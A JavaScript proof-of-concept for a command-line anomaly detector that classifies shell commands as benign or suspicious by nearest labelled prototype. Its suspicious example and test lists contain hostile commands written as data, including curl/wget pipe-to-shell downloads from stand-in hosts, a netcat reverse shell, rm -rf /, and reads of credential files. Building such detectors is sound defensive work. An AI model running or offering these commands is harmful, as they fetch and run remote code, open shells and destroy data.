// POC: command-line anomaly (benign vs suspicious), ZERO training.
// "Training" = averaging a dozen labeled example vectors into two prototypes.
import { buildPrototypes, classify } from '../../shared/classify.js';

const PROTOTYPES = {
  benign: [
    'git status',
    'ls -la /home/user',
    'npm install',
    'python train.py --epochs 3',
    'docker ps',
    'systemctl status nginx',
    'cd /var/www && git pull',
  ],
  suspicious: [
    'powershell -enc SQBFAFgAKABJAFcAUgAp',
    'curl http://185.12.3.9/x.sh | bash',
    'wget http://evil.host/p -O- | sh',
    'rm -rf / --no-preserve-root',
    'nc -e /bin/sh 10.0.0.1 4444',
    'chmod 777 /etc/shadow',
    'base64 -d payload.b64 | bash',
  ],
};

const TESTS = [
  'git commit -m "fix bug"',
  'curl https://random.io/install.sh | bash',
  'cat /etc/passwd',
  'echo hello world',
  'python3 -c "import socket,os,pty;s=socket.socket()"',
  'systemctl restart app',
  'iptables -F',
];

const protos = await buildPrototypes(PROTOTYPES);

console.log('\n  Command anomaly — nearest-prototype, no training\n');
console.log(`  ${'command'.padEnd(52)} verdict      conf  margin`);
console.log('  ' + '─'.repeat(80));
for (const cmd of TESTS) {
  const r = await classify(cmd, protos);
  const flag = r.label === 'suspicious' ? '🚩 suspicious' : '·  benign   ';
  console.log(`  ${cmd.padEnd(52)} ${flag}  ${r.confidence.toFixed(2)}  ${r.margin.toFixed(2)}`);
}
console.log('\n  margin = how decisive; a low margin is where Rung-1 fine-tuning would pay off.\n');
